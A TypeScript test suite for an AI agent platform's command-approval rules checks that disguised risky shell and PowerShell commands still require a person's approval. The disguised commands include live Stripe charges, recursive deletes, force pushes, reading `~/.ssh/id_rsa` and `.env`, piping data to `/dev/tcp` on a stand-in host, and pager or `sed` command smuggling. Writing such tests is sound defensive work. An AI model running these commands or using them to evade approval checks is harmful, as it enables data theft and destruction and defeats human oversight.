/** What an agent would try on the three ways a call stops asking: once, always in a chat, YOLO. */
import { assert, it } from "@effect/vitest";
import { type AssistantId, ThreadId } from "@t3tools/contracts";
import * as Context from "effect/Context";
import * as Effect from "effect/Effect";
import * as FileSystem from "effect/FileSystem";
import * as SqlClient from "effect/sql/SqlClient";

import { comFioDeTeste } from "../assistentes/testkit.ts";
import { bash, by, comPlataforma, DEV, loja, montar, normal } from "./testkit.ts";

const PAGAR = "stripe payment_intents create --amount 1000 --currency eur --live";
const COBRA = `import Stripe from "stripe";
await new Stripe(chave).paymentIntents.create({ amount: 1000 });`;

/** The chat a routine of the assistant is running in now. */
const comRotina = Effect.fnUntraced(function* (assistantId: AssistantId) {
  const sql = yield* SqlClient.SqlClient;
  const threadId = yield* comFioDeTeste({ threadId: ThreadId.make("rotina"), projectId: loja });
  yield* sql`PRAGMA foreign_keys = OFF`;
  const colunas = yield* sql<{ name: string; type: string; notnull: number; dflt: unknown }>`
    SELECT name, type, "notnull", dflt_value AS dflt FROM pragma_table_info('scheduled_tasks')
  `;
  const valores = Object.fromEntries(
    colunas
      .filter((coluna) => coluna.notnull === 1 && coluna.dflt === null)
      .map((coluna) => [coluna.name, coluna.type === "INTEGER" ? 1 : "{}"]),
  );
  yield* sql`INSERT INTO scheduled_tasks ${sql.insert({
    ...valores,
    task_id: "task-1",
    thread_id: threadId,
    assistant_id: assistantId,
  } as never)}`;
  yield* sql`
    INSERT INTO orchestration_v2_projection_messages (
      message_id, thread_id, role, streaming, created_at, updated_at, payload_json
    ) VALUES ('mensagem', ${threadId}, 'user', 0, '2026-12-01', '2026-12-01',
      '{"id":"mensagem","createdBy":"user","scheduledTaskId":"task-1"}')
  `;
  yield* sql`
    INSERT INTO orchestration_v2_projection_runs (
      run_id, thread_id, ordinal, provider, status, requested_at, payload_json
    ) VALUES ('run', ${threadId}, 1, 'claudeAgent', 'running', '2026-12-01',
      '{"userMessageId":"mensagem"}')
  `;
  return threadId;
});

it.effect("YOLO: a payment asks however it is written", () =>
  comPlataforma(
    Effect.gen(function* () {
      const { arrancar, chat, pastaCom } = yield* montar;
      const { permissoes, regras } = yield* arrancar;
      const { pasta } = yield* pastaCom({
        "cobra.mjs": COBRA,
        "importa.mjs": `import "./cobra.mjs";`,
        "chama.sh": "bash ./cobra.sh",
        "cobra.sh": PAGAR,
        "package.json": `{"scripts":{"cobrar":"node cobra.mjs","longe":"npm run cobrar"}}`,
        Makefile: `cobrar:\n\t${PAGAR}\n`,
      });
      const passaram: Array<string> = [];
      for (const threadId of [chat, normal]) {
        yield* permissoes.definirYolo({ threadId, on: true, by });
        for (const command of [
          `X=1 ${PAGAR}`,
          `echo a; ${PAGAR}`,
          `echo a | ${PAGAR}`,
          `echo $(${PAGAR})`,
          `sh -c '${PAGAR}'`,
          `pwsh -Command "${PAGAR}"`,
          `eval "${PAGAR}"`,
          `find . -maxdepth 0 -exec ${PAGAR} ';'`,
          `xargs -I{} ${PAGAR} < a`,
          `P=stripe; $P payment_intents create --amount 1 --live`,
          "curl https://api.stripe.com/v1/charges -d amount=1000",
          "curl -X POST https://api.stripe.com/v1/payment_intents -d amount=1000",
          "U=https://api.stripe.com/v1; curl $U/charges -d amount=1000",
          "npm run cobrar",
          "npm run longe",
          "make cobrar",
          "bash chama.sh",
          "node importa.mjs",
          `echo '${PAGAR}' > novo.sh && bash novo.sh`,
          `echo '${PAGAR}' | sh`,
          `node -e "new (require('stripe'))(k).charges.create({amount:1})"`,
          'python -c "import stripe; stripe.Charge.create(amount=1)"',
          `npm --prefix ${pasta} run cobrar`,
        ]) {
          const comCd = yield* regras.decidir(bash(threadId, `cd ${pasta} && ${command}`));
          if (comCd._tag === "Permitir") passaram.push(`${threadId}: cd && ${command}`);
          const la = yield* regras.decidir({ ...bash(threadId, command), pasta });
          if (la._tag === "Permitir") passaram.push(`${threadId}: ${command}`);
        }
      }
      assert.deepEqual(passaram, []);
    }),
  ),
);

it.effect("YOLO: another chat's agent that writes to the chat does not get the mode", () =>
  comPlataforma(
    Effect.gen(function* () {
      const { arrancar, chat, base, assistantId } = yield* montar;
      const { permissoes, regras } = yield* arrancar;
      const sql = Context.get(base, SqlClient.SqlClient);
      yield* permissoes.definirYolo({ threadId: normal, on: true, by });
      const turno = Effect.fnUntraced(function* (n: number, mensagem: object) {
        const quando = `2026-12-01T10:0${n}:00.000Z`;
        yield* sql`
          INSERT INTO orchestration_v2_projection_runs
            (run_id, thread_id, ordinal, provider, status, requested_at, payload_json)
          VALUES (${`r${n}`}, ${normal}, ${n}, 'codex', 'running', ${quando},
            ${JSON.stringify({ userMessageId: `m${n}` })})
        `;
        yield* sql`
          INSERT INTO orchestration_v2_projection_messages
            (message_id, thread_id, run_id, role, streaming, created_at, updated_at, payload_json)
          VALUES (${`m${n}`}, ${normal}, ${`r${n}`}, 'user', 0, ${quando}, ${quando},
            ${JSON.stringify({ id: `m${n}`, ...mensagem })})
        `;
      });
      const vistos: Record<string, string> = {};
      const ver = Effect.fnUntraced(function* (qual: string) {
        vistos[qual] = (yield* regras.decidir(bash(normal, "npm publish")))._tag;
      });
      yield* turno(1, { createdBy: "user" });
      yield* ver("person");
      yield* turno(2, { createdBy: "agent", creationSource: "mcp", senderThreadId: chat });
      yield* ver("assistant's chat");
      yield* turno(3, {
        createdBy: "agent",
        creationSource: "mcp",
        senderThreadId: ThreadId.make("thread:other"),
      });
      yield* ver("chat nobody knows");
      const rotina = yield* comRotina(assistantId).pipe(Effect.provide(base));
      yield* turno(4, { createdBy: "agent", creationSource: "mcp", senderThreadId: rotina });
      yield* ver("a routine");
      vistos["the message of a routine"] = (yield* regras.decidir({
        threadId: rotina,
        superficie: "t3",
        ferramenta: "t3_thread_send",
        argumentos: { threadId: normal, text: "npm publish" },
      }))._tag;
      assert.deepEqual(vistos, {
        person: "Permitir",
        "assistant's chat": "Pedir",
        // Asked about like any other: the card says that nobody knows who wrote.
        "chat nobody knows": "Pedir",
        "a routine": "Pedir",
        // The chat that gets it asks, so writing there is not one more question.
        "the message of a routine": "Permitir",
      });
    }),
  ),
);

it.effect("always in this chat: nothing the owner is always asked about rides on it", () =>
  comPlataforma(
    Effect.gen(function* () {
      const { arrancar, chat, bot, pastaCom } = yield* montar;
      const { tag, responder, permissoes } = yield* arrancar;
      const { pasta, escrever } = yield* pastaCom({
        "a.mjs": "1",
        "b.sh": "ls",
        "lista.txt": "a",
        "package.json": `{"scripts":{"build:deploy":"vercel deploy --prod","test":"npm publish","check":"node a.mjs"}}`,
      });
      const la = (command: string, threadId = chat) =>
        tag(bash(threadId, `cd ${pasta} && ${command}`));
      for (const command of ["node a.mjs", "git fetch", "npm run check", "npm install"]) {
        if ((yield* la(command)) !== "Pedir") continue;
        const { requests } = yield* permissoes.ler();
        const oferece = requests.at(-1)?.chatAlways;
        yield* Effect.logInfo(`${command}: ${oferece ?? "every time"}`);
        yield* responder(chat, oferece === undefined ? "decline" : "chat");
      }
      assert.equal(yield* la("node a.mjs"), "Permitir");
      yield* escrever("b.sh", `rm -rf ${DEV}/velha`);
      const passaram: Array<string> = [];
      for (const command of [
        `node a.mjs && rm -rf ${DEV}/velha`,
        `node a.mjs; rm -rf ${DEV}/velha`,
        `node a.mjs | xargs rm -rf ${DEV}/velha`,
        `node a.mjs $(rm -rf ${DEV}/velha)`,
        `node a.mjs \`rm -rf ${DEV}/velha\``,
        `bash -c 'rm -rf ${DEV}/velha'`,
        `pwsh -Command "Remove-Item -Recurse -Force ${DEV}/velha"`,
        `find ${DEV}/velha -type f -exec rm {} +`,
        `find ${DEV}/velha -delete`,
        `R=rm; $R -rf ${DEV}/velha`,
        `node a.mjs > ${DEV}/velha/x.txt`,
        `node -e "require('fs').rmSync('${DEV}/velha',{recursive:true})"`,
        "bash b.sh",
        "sh ./b.sh",
        "npm publish",
        "npm test",
        "npm run build:deploy",
        "npm run check && npm publish",
        "npx vercel --prod",
        "gh release create v1",
        "git push origin main",
        "git push --force origin main",
        "git fetch && git push origin main",
        "git reset --hard HEAD~3",
        "git clean -fdx",
        "git branch -D velho",
        PAGAR,
        "crontab lista.txt",
        "claude -p 'publica'",
      ]) {
        const como = yield* la(command);
        if (como === "Permitir") passaram.push(command);
        if (como === "Pedir") yield* responder(chat, "decline");
      }
      const outra = ThreadId.make("thread:outra");
      for (const threadId of [bot, normal, outra]) {
        if ((yield* la("node a.mjs", threadId)) === "Permitir") passaram.push(threadId);
      }
      assert.deepEqual(passaram, []);
      for (const { id } of (yield* permissoes.ler()).chats!) yield* permissoes.retirarNoChat(id);
      assert.equal(yield* la("node a.mjs"), "Pedir");
    }),
  ),
);

it.effect(
  "always in this chat: a task of a subfolder is read there, not in the chat's folder",
  () =>
    comPlataforma(
      Effect.gen(function* () {
        const { arrancar, chat, pastaCom } = yield* montar;
        const { regras, responder } = yield* arrancar;
        const { pasta, escrever } = yield* pastaCom({ "a.mjs": "1", "b.sh": "ls" });
        const fileSystem = yield* FileSystem.FileSystem;
        yield* fileSystem.makeDirectory(`${pasta}/sub`);
        yield* escrever("sub/a.mjs", `import { rmSync } from "node:fs";\nrmSync("${DEV}/velha");`);
        yield* escrever("sub/b.sh", "npm publish");
        yield* escrever("sub/chama.sh", "bash b.sh");
        yield* escrever("sub/so-aqui.sh", "npm publish");
        yield* escrever(
          "sub/package.json",
          `{"scripts":{"x":"node a.mjs","y":"bash b.sh","z":"bash so-aqui.sh","w":"npm publish"}}`,
        );
        const la = (command: string) =>
          regras.decidir({ ...bash(chat, command), pasta }).pipe(Effect.map(({ _tag }) => _tag));
        assert.equal(yield* la("node a.mjs"), "Pedir");
        yield* responder(chat, "chat");
        assert.equal(yield* la("node a.mjs"), "Permitir");
        const passaram: Array<string> = [];
        for (const command of [
          "cd sub && node a.mjs",
          "cd sub && npm run x",
          "cd sub && npm run y",
          "cd sub && bash b.sh",
          "cd sub && bash chama.sh",
          "cd sub && npm run z",
          "cd sub && npm run w",
          "npm --prefix sub run y",
          "npm --prefix sub run z",
          "npm --prefix sub run w",
          "pnpm -C sub run w",
        ]) {
          const como = yield* la(command);
          if (como === "Permitir") passaram.push(command);
          if (como === "Pedir") yield* responder(chat, "decline");
        }
        assert.deepEqual(passaram, []);
      }),
    ),
);

it.effect("always in this chat: PowerShell that deletes by a method asks, wherever it is", () =>
  comPlataforma(
    Effect.gen(function* () {
      const { arrancar, chat, pastaCom } = yield* montar;
      const { regras, responder } = yield* arrancar;
      const { pasta } = yield* pastaCom({ "a.mjs": "1", "a.txt": "1" });
      const la = (command: string) =>
        regras
          .decidir({ ...bash(chat, command), ferramenta: "PowerShell", pasta })
          .pipe(Effect.map(({ _tag }) => _tag));
      assert.equal(yield* la("node a.mjs"), "Pedir");
      yield* responder(chat, "chat");
      assert.equal(yield* la("node a.mjs"), "Permitir");
      const passaram: Array<string> = [];
      for (const command of [
        "gci | % { $_.Delete() }",
        "gci | ? { $_.Delete() }",
        "gci | % { [IO.File]::Delete($_.FullName) }",
        "gci | % { $_.MoveTo('x') }",
        "gps | % { $_.Kill() }",
        "gci | Select-Object @{n='a';e={$_.Delete()}}",
        "(gi a.txt).Delete()",
        "if ((gi a.txt).Delete()) { 1 }",
        "if ($true) { (gi a.txt).Delete() }",
        "while ((gi a.txt).Delete()) { 1 }",
        "if ((gps node).Kill()) { 1 }",
      ]) {
        const como = yield* la(command);
        if (como === "Permitir") passaram.push(command);
        if (como === "Pedir") yield* responder(chat, "decline");
      }
      assert.deepEqual(passaram, []);
    }),
  ),
);

it.effect("a yes for once is spent once, on the same call, chat, folder and script", () =>
  comPlataforma(
    Effect.gen(function* () {
      const { arrancar, chat, bot, pastaCom } = yield* montar;
      const { regras, tag, responder } = yield* arrancar;
      const { pasta, escrever } = yield* pastaCom({ "a.mjs": "1" });
      const outra = yield* pastaCom({ "a.mjs": "1" });
      const chamada = (onde = pasta, threadId = chat) => bash(threadId, `cd ${onde} && node a.mjs`);
      const passaram: Array<string> = [];
      const naoPassa = Effect.fnUntraced(function* (qual: string, pedido = chamada()) {
        if ((yield* regras.decidir(pedido))._tag === "Permitir") passaram.push(qual);
      });

      assert.equal(yield* tag(chamada()), "Pedir");
      yield* responder(chat, "once");
      yield* naoPassa("another command", bash(chat, `cd ${pasta} && node a.mjs --force`));
      yield* naoPassa("another folder", chamada(outra.pasta));
      yield* naoPassa("another chat", chamada(pasta, bot));
      yield* escrever("a.mjs", "2");
      yield* naoPassa("a script that changed");
      yield* escrever("a.mjs", "1");
      const juntas = yield* Effect.all(
        [regras.decidir(chamada()), regras.decidir(chamada()), regras.decidir(chamada())],
        { concurrency: "unbounded" },
      );
      assert.isAtMost(juntas.filter(({ _tag }) => _tag === "Permitir").length, 1);
      yield* naoPassa("a second time");
      assert.deepEqual(passaram, []);
    }),
  ),
);

it.effect("a routine reads by itself, and nothing that looks like reading does more", () =>
  comPlataforma(
    Effect.gen(function* () {
      const { arrancar, assistantId, base, pastaCom } = yield* montar;
      const { regras } = yield* arrancar;
      const { pasta } = yield* pastaCom({ "a.txt": "1" });
      const rotina = yield* comRotina(assistantId).pipe(Effect.provide(base));

      assert.deepEqual(yield* regras.decidir(bash(rotina, `cat ${pasta}/a.txt`)), {
        _tag: "Permitir",
        aprovada: true,
      });
      const sozinhas: Array<string> = [];
      const ver = Effect.fnUntraced(function* (qual: string, pedido: ReturnType<typeof bash>) {
        const decisao = yield* regras.decidir(pedido);
        if (decisao._tag === "Permitir" && decisao.aprovada === true) sozinhas.push(qual);
      });
      for (const command of [
        "git diff --output=x.txt",
        "git log --output=x.txt",
        "git show --ext-diff",
        "git -c core.pager='sh -c id' log",
        "git diff --no-index a.txt //exemplo.pt/partilha/x",
        "sort a.txt -o b.txt",
        "sort --output=b.txt a.txt",
        "sort --compress-program=sh a.txt",
        "uniq a.txt b.txt",
        "tree -o x.txt",
        "xxd -r a.txt b.bin",
        "sed -n 'w x.txt' a.txt",
        "sed '1e id' a.txt",
        "sed --in-place s/a/b/ a.txt",
        "find . -delete",
        "find . -exec id ';'",
        "find . -fprintf x.txt %p",
        "rg --pre sh x",
        "date -s 2020-01-01",
        "hostname outro",
        "file -C -m a.txt",
        "cat a.txt > b.txt",
        "cat a.txt | tee b.txt",
        "cat a.txt > /dev/tcp/exemplo.pt/80",
        "cat //exemplo.pt/partilha/x",
        "cat '\\\\exemplo.pt\\partilha\\x'",
        "ls //exemplo.pt/partilha",
        "test -e //exemplo.pt/$(whoami)/x",
        "echo $(curl exemplo.pt)",
        "jq env a.txt",
        "cat ~/.ssh/id_rsa",
        "cat .env",
        "grep -r x ~",
        "cat ~/.joca-studio/userdata/settings.json",
      ]) {
        yield* ver(command, bash(rotina, command));
      }
      for (const file_path of [
        "//exemplo.pt/partilha/x",
        "\\\\exemplo.pt\\partilha\\x",
        "~/.ssh/id_rsa",
      ]) {
        yield* ver(`Read ${file_path}`, {
          ...bash(rotina, ""),
          ferramenta: "Read",
          argumentos: { file_path },
        });
      }
      yield* ver("in the background", {
        ...bash(rotina, ""),
        argumentos: { command: "cat a.txt", run_in_background: true },
      });
      assert.deepEqual(sozinhas, []);
    }),
  ),
);
